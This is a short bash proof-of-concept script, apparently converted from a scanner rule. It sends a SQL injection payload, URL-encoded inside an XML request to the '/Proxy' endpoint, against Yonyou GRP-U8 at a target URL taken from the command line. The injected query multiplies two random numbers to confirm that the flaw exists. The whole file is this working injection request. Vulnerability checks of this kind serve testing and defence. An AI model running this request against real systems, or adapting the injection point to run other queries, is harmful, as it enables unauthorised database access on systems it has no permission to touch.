#!/bin/bash
# Converted from pocs\yonyou-grp-u8-sqli.yml

r1=$(( $RANDOM % (44800 - 40000) + 40000 ))
r2=$(( $RANDOM % (44800 - 40000) + 40000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/Proxy" "cVer=9.8.0&dp=%3c?xml%20version%3d%221.0%22%20encoding%3d%22GB2312%22?%3e%3cR9PACKET%20version%3d%221%22%3e%3cDATAFORMAT%3eXML%3c%2fDATAFORMAT%3e%3cR9FUNCTION%3e%3cNAME%3eAS_DataRequest%3c%2fNAME%3e%3cPARAMS%3e%3cPARAM%3e%3cNAME%3eProviderName%3c%2fNAME%3e%3cDATA%20format%3d%22text%22%3eDataSetProviderData%3c%2fDATA%3e%3c%2fPARAM%3e%3cPARAM%3e%3cNAME%3eData%3c%2fNAME%3e%3cDATA%20format%3d%22text%22%3e%20select%20$r1%2a$r2%20%3c%2fDATA%3e%3c%2fPARAM%3e%3c%2fPARAMS%3e%3c%2fR9FUNCTION%3e%3c%2fR9PACKET%3e
"
